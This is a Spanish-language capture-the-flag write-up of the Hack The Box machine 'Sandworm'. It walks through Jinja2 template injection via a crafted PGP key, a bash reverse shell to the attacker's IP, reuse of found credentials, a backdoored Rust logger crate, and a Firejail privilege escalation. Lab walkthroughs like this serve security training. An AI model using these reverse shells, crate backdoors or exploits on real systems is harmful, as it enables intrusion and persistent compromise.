---
title: 'Writeup - Máquina «Sandworm» de Hack The Box'
description: 'Resolución paso a paso de la máquina «Sandworm» de Hack The Box.'
publishedAt: '2023-07-18'
readTimeMinutes: 35
category: 'WriteUp'
tags: [HackTheBox, PGP, GPG, GnuPG, Python, Linux]
image: './sandworm.webp'
thumbnail: './thumbnail.svg'
featured: false
---

La marca **######** indica que se omitió información por motivos prácticos.

## Enumeración remota

### Puertos

Primero se comprueba con un ping si el host responde.

```bash
$ ping -c 1 10.10.11.218
PING 10.10.11.218 (10.10.11.218) 56(84) bytes of data.
64 bytes from 10.10.11.218: icmp_seq=1 ttl=63 time=80.8 ms

--- 10.10.11.218 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 80.841/80.841/80.841/0.000 ms
```

A continuación, se escanean los puertos de la máquina. En este caso se utiliza el parámetro `-Pn` para omitir la detección previa del host, ya que esta puede fallar al usar una **VPN**.

```bash
$ nmap 10.10.11.218 -Pn
Starting Nmap 7.93 ( https://nmap.org ) at 2023-07-18 13:38 CST
Nmap scan report for 10.10.11.218
Host is up (0.087s latency).
Not shown: 997 closed tcp ports (reset)
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https

Nmap done: 1 IP address (1 host up) scanned in 1.54 seconds
```

En este caso, el escaneo básico identifica varios puertos de interés. La opción `-A` incluye la detección del sistema operativo y de las versiones de los servicios, la ejecución de scripts básicos de reconocimiento y el trazado de la ruta. Para reducir el tiempo de escaneo en este entorno controlado, se utiliza la plantilla de temporización `-T` con el valor `5`.

```bash
$ nmap -A -T5 10.10.11.218 -Pn
Starting Nmap 7.93 ( https://nmap.org ) at 2023-07-18 13:40 CST
Nmap scan report for 10.10.11.218
Host is up (0.081s latency).
Not shown: 997 closed tcp ports (reset)
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 b7896c0b20ed49b2c1867c2992741c1f (ECDSA)
|_  256 18cd9d08a621a8b8b6f79f8d405154fb (ED25519)
80/tcp  open  http     nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to https://ssa.htb/
443/tcp open  ssl/http nginx 1.18.0 (Ubuntu)
| ssl-cert: Subject: commonName=SSA/organizationName=Secret Spy Agency/stateOrProvinceName=Classified/countryName=SA
| Not valid before: 2023-05-04T18:03:25
|_Not valid after:  2050-09-19T18:03:25
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Secret Spy Agency | Secret Security Service
######
```

El servicio web redirige las peticiones a **HTTPS** en el dominio `ssa.htb`. Al ejecutar `ping` con ese nombre, se observa que la máquina local desconoce la dirección **IP** asociada al dominio.

```bash
$ ping -c 1 ssa.htb
ping: ssa.htb: Nombre o servicio desconocido
```

En este CTF se añade la entrada `10.10.11.218  ssa.htb` al archivo `/etc/hosts`. Así, la máquina local puede resolver el nombre del dominio y acceder a la página web.

```bash
$ ping -c 1 ssa.htb
PING ssa.htb (10.10.11.218) 56(84) bytes of data.
64 bytes from ssa.htb (10.10.11.218): icmp_seq=1 ttl=63 time=80.6 ms

--- ssa.htb ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 80.629/80.629/80.629/0.000 ms
```

### Página web

![Página principal de ssa.htb](./ssa-web.webp)

La sección de contacto de la página menciona **PGP**. El uso de `Flask` también llama la atención y plantea la posibilidad de una inyección de plantillas del lado del servidor (**Server-Side Template Injection** o **SSTI**).

![Formulario de contacto de ssa.htb](./ssa-contact.webp)

Una posibilidad sería que se produjera un ataque de **Cross-Site Scripting (XSS)** cuando un usuario leyera los mensajes enviados, pero ese no es el vector de ataque en este caso. Al final del formulario aparece el enlace **«Don't know how to use PGP? Check out our guide»**, que lleva a una guía sobre las funciones de **PGP/GPG**.

![Guía de GPG en ssa.htb](./ssa-guide.webp)

La página también proporciona una clave pública **PGP** para las pruebas.

![Clave pública GPG de ssa.htb](./ssa-gpgkey.webp)

### PGP/GPG

**Pretty Good Privacy** es un programa que permite cifrar información. Combina funciones hash, compresión de datos, criptografía simétrica y criptografía asimétrica para proteger los datos. **PGP** es un criptosistema híbrido que aprovecha las ventajas de ambos tipos de cifrado. También permite firmar digitalmente mensajes y archivos para verificar su autenticidad e integridad.

En **Linux** se puede utilizar [GnuPG](https://gnupg.org/index.html) para trabajar con **PGP**. Este **CTF** requiere numerosas pruebas y `gpg` guarda las claves públicas y privadas en el perfil de **GnuPG**. Para agilizar estas operaciones se desarrolló [gpg-pysuite](https://github.com/marcvspt/gpg-pysuite), una herramienta escrita en **Python 3**.

**GPG** (GNU Privacy Guard) es una alternativa de software libre a **PGP** para el cifrado y la firma digital. En adelante se utilizará el término **GPG**, salvo cuando se cite información de `ssa.htb`.

```bash
$ python3 gpg_pysuite.py -h
usage: gpg_pysuite.py [-h] {generate,encrypt,decrypt,sign,verify} ...

GPG Python suite

positional arguments:
    {generate,encrypt,decrypt,sign,verify}

optional arguments:
    -h, --help          show this help message and exit
```

Se crea un par de **claves GPG** y se prueban algunas funciones de la página con los datos que solicita cada una.

```bash
$ python3 gpg_pysuite.py generate -p password123 -n marcvs -e marcvs@ssa.htb

[+] Keys generated successfully

$ ls
file_gpg.priv.asc  file_gpg.pub.asc  gpg_pysuite.py
```

Una de las funciones de la página presenta un comportamiento llamativo. Al verificar la firma de un mensaje con la **clave pública GPG**, la página muestra el nombre del titular.

![Verificación de firmas GPG en ssa.htb](./ssa-verify.webp)

Esto sucede porque la clave pública contiene información que identifica a su titular. Estos datos se pueden consultar con la aplicación en línea [GPG-DECODER](https://cirw.in/gpg-decoder/).

![Clave pública en el decodificador GPG](./ssa-gpgdecoder.webp)

## Usuario con privilegios limitados

### SSTI

En este punto se evalúa la posibilidad de una **inyección de plantillas del lado del servidor**. Esta vulnerabilidad, conocida como **SSTI**, se produce cuando el servidor interpreta los datos de entrada del usuario como parte de una plantilla. Un atacante podría aprovechar la sintaxis de la plantilla para ejecutar código malicioso en el servidor.

La hipótesis es que la función de verificación devuelve el nombre y quizá el correo electrónico del titular, y que la aplicación en `Flask` incorpora esos datos a la plantilla. La siguiente prueba permite comprobarlo.

Primero se crea el par de claves con una prueba básica de **SSTI** para `flask-jinja2`.

![Prueba de SSTI en el formulario de verificación de ssa.htb](./ssa-ssti.webp)

Se firma un mensaje de prueba.

```bash
$ python3 gpg_pysuite.py sign -c ssti-tests.pub.asc -k ssti-tests.priv.asc -p password123 -m "Hola mundo"

[+] Message signed successfully

-----BEGIN PGP SIGNED MESSAGE-----
Hash: SHA512

Hola mundo
-----BEGIN PGP SIGNATURE-----
#####
```

La aplicación interpreta la carga útil y devuelve el resultado esperado tanto en el nombre como en el correo electrónico.

![Mensaje de verificación durante la prueba de SSTI](./ssa-ssti-detection.webp)

### RCE (usuario con privilegios limitados)

La prueba de ejecución del comando `id` se basa en la información de [PayloadAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#jinja2) y [HackTricks](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection/jinja2-ssti).

![Comando id en la prueba de SSTI](./ssa-ssti-id.webp)

El resultado confirma que el comando se ejecutó con la cuenta de `atlas`.

![Resultado del comando id en la prueba de SSTI](./ssa-ssti-id-res.webp)

Los comandos largos o con numerosos caracteres especiales son difíciles de leer y ejecutar. En esta prueba se utiliza la codificación `base64` para la carga útil y se prueban comandos más cortos. No se consigue leer el archivo `id_rsa`.

```bash
$ echo "bash -i >& /dev/tcp/10.10.14.176/443 0>&1" -n | base64
YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4xNzYvNDQzIDA+JjEgLW4K
```

Se generan las nuevas claves y la firma con la carga útil para establecer una **conexión inversa**.

![Captura de la conexión inversa en la prueba de SSTI](./ssa-ssti-revshell.webp)

El puerto de destino queda a la escucha de la **conexión inversa**.

```bash
$ nc -nlvp 443
Ncat: Version 7.92 ( https://nmap.org/ncat )
Ncat: Listening on :::443
Ncat: Listening on 0.0.0.0:443
Ncat: Connection from 10.10.11.218.
Ncat: Connection from 10.10.11.218:58168.
bash: cannot set terminal process group (-1): Inappropriate ioctl for device
bash: no job control in this shell
/usr/local/sbin/lesspipe: 1: dirname: not found
atlas@sandworm:/var/www/html/SSA$ id
id
uid=1000(atlas) gid=1000(atlas) groups=1000(atlas)
atlas@sandworm:/var/www/html/SSA$
```

### Salida del entorno aislado

Ya se dispone de acceso a la máquina, pero el entorno aislado impide ejecutar varios comandos.

```bash
atlas@sandworm:/$ uname -a
uname -a
Could not find command-not-found database. Run 'sudo apt update' to populate it.
uname: command not found
atlas@sandworm:/$ hostname -I
hostname -I
Could not find command-not-found database. Run 'sudo apt update' to populate it.
hostname: command not found
atlas@sandworm:/var/www/html/SSA$
```

En el directorio personal de `atlas`, dentro de `/home`, se encuentra un archivo `.json`.

```bash
atlas@sandworm:~$ ls -l .config/
ls -l .config/
total 4
dr-------- 2 nobody nogroup   40 Jun 19 18:30 firejail
drwxrwxr-x 3 nobody atlas   4096 Jan 15 07:48 httpie
atlas@sandworm:~$ ls -l .config/httpie/
ls -l .config/httpie/
total 4
drwxrwxr-x 3 root atlas 4096 Jan 15  2023 sessions
atlas@sandworm:~$ ls -l .config/httpie/sessions/
ls -l .config/httpie/sessions/
total 4
drwxrwx--- 2 root atlas 4096 May  4 17:30 localhost_5000
atlas@sandworm:~$ ls -l .config/httpie/sessions/localhost_5000/
 ls -l .config/httpie/sessions/localhost_5000/
total 4
-rw-r--r-- 1 root atlas 611 May  4 17:26 admin.json
atlas@sandworm:~$ cat .config/httpie/sessions/localhost_5000/admin.json
cat .config/httpie/sessions/localhost_5000/admin.json
{
    "__meta__": {
        "about": "HTTPie session file",
        "help": "https://httpie.io/docs#sessions",
        "httpie": "2.6.0"
    },
    "auth": {
        "password": "quietLiketheWind22",
        "type": null,
        "username": "silentobserver"
    },
    "cookies": {
        "session": {
            "expires": null,
            "path": "/",
            "secure": false,
            "value": "eyJfZmxhc2hlcyI6W3siIHQiOlsibWVzc2FnZSIsIkludmFsaWQgY3JlZGVudGlhbHMuIl19XX0.Y-I86w.JbELpZIwyATpR58qg1MGJsd6FkA"
        }
    },
    "headers": {
        "Accept": "application/json, */*;q=0.5"
    }
}
```

El archivo contiene un nombre de usuario y una contraseña (`silentobserver:quietLiketheWind22`). La conexión como `atlas` falla, por lo que se prueban las credenciales tal como aparecen en el archivo.

```bash
$ sshpass -p "quietLiketheWind22" ssh silentobserver@10.10.11.218
#####
silentobserver@sandworm:~$ ls
user.txt
sau@sandworm:~$ cat user.txt
f9d**************************637
```

## Escalada de privilegios

### Enumeración local

Una vía potencial de escalada de privilegios es la búsqueda de ejecutables con el bit **SUID**. En este caso se encuentra uno en `/opt/tipnet/target/debug/tipnet`. Su propietario es `atlas`, lo que plantea la posibilidad de que un comando inyectado mediante este binario se ejecute con los privilegios de ese usuario.

```bash
silentobserver@sandworm:/opt/tipnet/target/debug$ ls -la
total 57800
drwxrwxr-x   7 root  atlas     4096 Jun  6 11:49 .
drwxr-xr-x   3 root  atlas     4096 Jun  6 11:49 ..
-rwxrwxr--   1 root  atlas        0 Feb  8 09:10 .cargo-lock
drwxrwxr-- 472 root  atlas    24576 Jun  6 11:49 .fingerprint
drwxrwxr-x 142 atlas atlas    12288 Jun  6 11:49 build
drwxrwxr-x   2 atlas atlas    69632 Jun  6 11:49 deps
drwxrwxr-x   2 atlas atlas     4096 Jun  6 11:49 examples
drwxrwxr-x   6 atlas atlas     4096 Jun  6 11:49 incremental
-rwsrwxr-x   2 atlas atlas 59047248 Jun  6 10:00 tipnet
-rw-rw-r--   1 atlas atlas       87 May  4 17:24 tipnet.d
```

A continuación, se examina el funcionamiento de la herramienta.

```bash
silentobserver@sandworm:/opt/tipnet/target/debug$ ./tipnet

             ,,
MMP""MM""YMM db          `7MN.   `7MF'         mm
P'   MM   `7               MMN.    M           MM
     MM    `7MM `7MMpdMAo. M YMb   M  .gP"Ya mmMMmm
     MM      MM   MM   `Wb M  `MN. M ,M'   Yb  MM
     MM      MM   MM    M8 M   `MM.M 8M""""""  MM
     MM      MM   MM   ,AP M     YMM YM.    ,  MM
   .JMML.  .JMML. MMbmmd'.JML.    YM  `Mbmmd'  `Mbmo
                  MM
                .JMML.


Select mode of usage:
a) Upstream
b) Regular (WIP)
c) Emperor (WIP)
d) SQUARE (WIP)
e) Refresh Indeces
```

Al revisar la ruta `/opt/tipnet/src`, se observa que el código fuente de la aplicación es legible.

```rust
extern crate logger;
use sha2::{Digest, Sha256};
use chrono::prelude::*;
use mysql::*;
use mysql::prelude::*;
use std::fs;
use std::process::Command;
use std::io;

// We don't spy on you... much.

struct Entry {
    timestamp: String,
    target: String,
    source: String,
    data: String,
}

fn main() {
    println!("
             ,,
MMP\"\"MM\"\"YMM db          `7MN.   `7MF'         mm
P'   MM   `7               MMN.    M           MM
     MM    `7MM `7MMpdMAo. M YMb   M  .gP\"Ya mmMMmm
     MM      MM   MM   `Wb M  `MN. M ,M'   Yb  MM
     MM      MM   MM    M8 M   `MM.M 8M\"\"\"\"\"\"  MM
     MM      MM   MM   ,AP M     YMM YM.    ,  MM
   .JMML.  .JMML. MMbmmd'.JML.    YM  `Mbmmd'  `Mbmo
                  MM
                .JMML.

");


    let mode = get_mode();

    if mode == "" {
        return;
    }
    else if mode != "upstream" && mode != "pull" {
        println!("[-] Mode is still being ported to Rust; try again later.");
        return;
    }

    let mut conn = connect_to_db("Upstream").unwrap();


    if mode == "pull" {
        let source = "/var/www/html/SSA/SSA/submissions";
        pull_indeces(&mut conn, source);
        println!("[+] Pull complete.");
        return;
    }

    println!("Enter keywords to perform the query:");
    let mut keywords = String::new();
    io::stdin().read_line(&mut keywords).unwrap();

    if keywords.trim() == "" {
        println!("[-] No keywords selected.\n\n[-] Quitting...\n");
        return;
    }

    println!("Justification for the search:");
    let mut justification = String::new();
    io::stdin().read_line(&mut justification).unwrap();

    // Get Username
    let output = Command::new("/usr/bin/whoami")
        .output()
        .expect("nobody");

    let username = String::from_utf8(output.stdout).unwrap();
    let username = username.trim();

    if justification.trim() == "" {
        println!("[-] No justification provided. TipNet is under 702 authority; queries don't need warrants, but need to be justified. This incident has been logged and will be reported.");
        logger::log(username, keywords.as_str().trim(), "Attempted to query TipNet without justification.");
        return;
    }

    logger::log(username, keywords.as_str().trim(), justification.as_str());

    search_sigint(&mut conn, keywords.as_str().trim());

}

fn get_mode() -> String {

    let valid = false;
    let mut mode = String::new();

    while ! valid {
        mode.clear();

        println!("Select mode of usage:");
        print!("a) Upstream \nb) Regular (WIP)\nc) Emperor (WIP)\nd) SQUARE (WIP)\ne) Refresh Indeces\n");

        io::stdin().read_line(&mut mode).unwrap();

        match mode.trim() {
            "a" => {
                 println!("\n[+] Upstream selected");
                 return "upstream".to_string();
            }
            "b" => {
                 println!("\n[+] Muscular selected");
                 return "regular".to_string();
            }
            "c" => {
                 println!("\n[+] Tempora selected");
                 return "emperor".to_string();
            }
            "d" => {
                println!("\n[+] PRISM selected");
                return "square".to_string();
            }
            "e" => {
                println!("\n[!] Refreshing indeces!");
                return "pull".to_string();
            }
            "q" | "Q" => {
                println!("\n[-] Quitting");
                return "".to_string();
            }
            _ => {
                println!("\n[!] Invalid mode: {}", mode);
            }
        }
    }
    return mode;
}

fn connect_to_db(db: &str) -> Result<mysql::PooledConn> {
    let url = "mysql://tipnet:4The_Greater_GoodJ4A@localhost:3306/Upstream";
    let pool = Pool::new(url).unwrap();
    let mut conn = pool.get_conn().unwrap();
    return Ok(conn);
}

fn search_sigint(conn: &mut mysql::PooledConn, keywords: &str) {
    let keywords: Vec<&str> = keywords.split(" ").collect();
    let mut query = String::from("SELECT timestamp, target, source, data FROM SIGINT WHERE ");

    for (i, keyword) in keywords.iter().enumerate() {
        if i > 0 {
            query.push_str("OR ");
        }
        query.push_str(&format!("data LIKE '%{}%' ", keyword));
    }
    let selected_entries = conn.query_map(
        query,
        |(timestamp, target, source, data)| {
            Entry { timestamp, target, source, data }
        },
        ).expect("Query failed.");
    for e in selected_entries {
        println!("[{}] {} ===> {} | {}",
                 e.timestamp, e.source, e.target, e.data);
    }
}

fn pull_indeces(conn: &mut mysql::PooledConn, directory: &str) {
    let paths = fs::read_dir(directory)
        .unwrap()
        .filter_map(|entry| entry.ok())
        .filter(|entry| entry.path().extension().unwrap_or_default() == "txt")
        .map(|entry| entry.path());

    let stmt_select = conn.prep("SELECT hash FROM tip_submissions WHERE hash = :hash")
        .unwrap();
    let stmt_insert = conn.prep("INSERT INTO tip_submissions (timestamp, data, hash) VALUES (:timestamp, :data, :hash)")
        .unwrap();

    let now = Utc::now();

    for path in paths {
        let contents = fs::read_to_string(path).unwrap();
        let hash = Sha256::digest(contents.as_bytes());
        let hash_hex = hex::encode(hash);

        let existing_entry: Option<String> = conn.exec_first(&stmt_select, params! { "hash" => &hash_hex }).unwrap();
        if existing_entry.is_none() {
            let date = now.format("%Y-%m-%d").to_string();
            println!("[+] {}\n", contents);
            conn.exec_drop(&stmt_insert, params! {
                "timestamp" => date,
                "data" => contents,
                "hash" => &hash_hex,
                },
                ).unwrap();
        }
    }
    logger::log("ROUTINE", " - ", "Pulling fresh submissions into database.");

}
```

El código contiene la declaración `extern crate logger;`. A continuación, se buscan referencias a `logger` en `/opt/tipnet`.

```bash
silentobserver@sandworm:/opt/tipnet$ grep -r "logger" 2>/dev/null
Cargo.toml:logger = {path = "../crates/logger"}
#####
```

Se trata de una dependencia personalizada que se encuentra en `/opt/crates/logger`. El archivo de código fuente de Rust está en `src/lib.rs`. El grupo al que pertenece el usuario tiene permisos de lectura y escritura sobre ese archivo.

```bash
silentobserver@sandworm:/opt/crates/logger/src$ ls -la
total 12
drwxrwxr-x 2 atlas silentobserver 4096 May  4 17:12 .
drwxr-xr-x 5 atlas silentobserver 4096 May  4 17:08 ..
-rw-rw-r-- 1 atlas silentobserver  732 May  4 17:12 lib.rs
```

### RCE (escalada)

La herramienta [pspy](https://github.com/DominicBreuker/pspy/releases) permite observar qué tareas se ejecutan periódicamente y qué usuario las ejecuta. En este caso, el usuario con **UID 0** (`root`) está compilando un binario con `cargo`.

```bash
#####
2023/07/18 21:24:01 CMD: UID=0     PID=38126  | /bin/sh -c cd /opt/tipnet && /bin/echo "e" | /bin/sudo -u atlas /usr/bin/cargo run --offline
#####
```

El binario `tipnet` llama a la función `log` al final de cada ejecución. Esto plantea la posibilidad de que una modificación de `pub fn log` permita ejecutar un comando tras la recompilación del proyecto de Rust.

```rust
//#####
  logger::log("ROUTINE", " - ", "Pulling fresh submissions into database.");

}
```

La siguiente prueba modifica `lib.rs` para establecer una **conexión inversa**.

```rust
extern crate chrono;

use std::fs::OpenOptions;
use std::io::Write;
use chrono::prelude::*;
use std::process::Command; //AÑADIMOS ESTO PARA PODER EJECUTAR COMANDOS

pub fn log(user: &str, query: &str, justification: &str) {
    let command = "bash -i >& /dev/tcp/10.10.14.176/443 0>&1";

    let output = Command::new("bash")
        .arg("-c")
        .arg(command)
        .output()
        .expect("failed");

    let now = Local::now();
    let timestamp = now.format("%Y-%m-%d %H:%M:%S").to_string();
//#####
```

La conexión depende de que se compile el binario `/opt/tipnet/target/debug/tipnet`. Es posible que el primer intento falle porque la máquina restaura los archivos.

```bash
$ nc -nlvp 443
Ncat: Version 7.92 ( https://nmap.org/ncat )
Ncat: Listening on :::443
Ncat: Listening on 0.0.0.0:443
Ncat: Connection from 10.10.11.218.
Ncat: Connection from 10.10.11.218:45960.
bash: cannot set terminal process group (38829): Inappropriate ioctl for device
bash: no job control in this shell
atlas@sandworm:/opt/tipnet$ id
id
uid=1000(atlas) gid=1000(atlas) groups=1000(atlas),1002(jailer)
atlas@sandworm:/opt/tipnet$ hostname -I
hostname -I
10.10.11.218
atlas@sandworm:/opt/tipnet$
```

### Acceso como root

La sesión vuelve a pertenecer a `atlas`, esta vez fuera de Firejail. El usuario forma parte del grupo `jailer`. Con `find` se comprueba a qué archivos tiene acceso el grupo.

```bash
atlas@sandworm:~$ find / -group jailer -ls 2>/dev/null
     1344   1740 -rwsr-x---   1 root     jailer    1777952 Nov 29  2022 /usr/local/bin/firejail
```

El binario `firejail` tiene activado el bit **SUID** y pertenece a `root`. La versión instalada sirve de referencia para investigar posibles vulnerabilidades.

La búsqueda devuelve varios artículos sobre **escalada de privilegios**. La publicación de [exploit-notes](https://exploit-notes.hdks.org/exploit/linux/privilege-escalation/#firejail) describe el uso de un script de **Python**.

Antes de ejecutar el script, se necesita otra conexión como `atlas`, ya que el exploit queda a la espera de que la segunda sesión se una al proceso de Firejail identificado por su PID. En este ejemplo se utiliza la clave pública `id_rsa.pub` en el archivo `authorized_keys` del directorio `.ssh`.

```bash
atlas@sandworm:/tmp/tmp.E649KRelDj$ python3 exploit.py
You can now run 'firejail --join=40143' in another terminal to obtain a shell where 'sudo su -' should grant you a root shell.
```

En la otra conexión se ejecuta el comando indicado por el script y, a continuación, `su -` para acceder como `root`.

```bash
atlas@sandworm:~$ firejail --join=40143
changing root to /proc/40143/root
Warning: cleaning all supplementary groups
Child process initialized in 6.76 ms
atlas@sandworm:~$ su -
root@sandworm:~# id
uid=0(root) gid=0(root) groups=0(root)
root@sandworm:~# cat root.txt
e48**************************655
```
